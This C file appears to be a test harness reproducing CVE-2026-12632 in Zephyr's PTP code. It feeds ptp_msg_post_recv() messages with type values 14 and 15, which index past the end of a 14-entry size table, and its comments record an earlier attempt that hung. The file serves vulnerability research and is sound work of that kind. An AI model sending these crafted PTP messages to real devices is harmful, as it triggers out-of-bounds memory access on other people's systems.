/*
 * R26, class A. CVE-2026-12632: ptp_msg_post_recv() of the port, unmodified, with a message whose type nibble is 14 or 15;
 * the function indexes static const int msg_size[14] with it.
 */
#include "harness.h"
#include <zephyr/net/ptp.h>
#include <zephyr/net/net_ip.h>
#include "clock.h"
#include "msg.h"
#include "port.h"

static struct ptp_msg m;
static struct ptp_port port;
static void t_ptp(void)
{
	memset(&m, 0, sizeof(m));
	m.header.type_major_sdo_id = (uint8_t)arg;
	m.header.version = 2;
	/* Second attempt (orig3_R26.sh): for type 13, the last valid element, the count is the size of that message, so that no
	 * TLV follows. In the first attempt (orig2_R26.log) the count was 64 for every type and the call for type 13 did not
	 * return in 5 s in either build: the function went on to parse the 16 zero bytes after the message as TLVs. */
	int cnt = (arg == 0x0D) ? (int)sizeof(struct ptp_management_msg) : 64;

	m.header.msg_length = htons(cnt);
	res = ptp_msg_post_recv(&port, &m, cnt);
}

int main(void)
{
	static const int type[] = { 0x00, 0x0D, 0x0E, 0x0F };
	char what[64];

	for (size_t i = 0; i < ARRAY_SIZE(type); i++) {
		const char *o = run(t_ptp, type[i]);

		snprintk(what, sizeof(what), "msg_size[14] ints; message type=%d", type[i]);
		ROW("CVE-2026-12632", "ptp_msg_post_recv", what, o);
	}
	printk("DONE|orig_ptp\n");
	return 0;
}
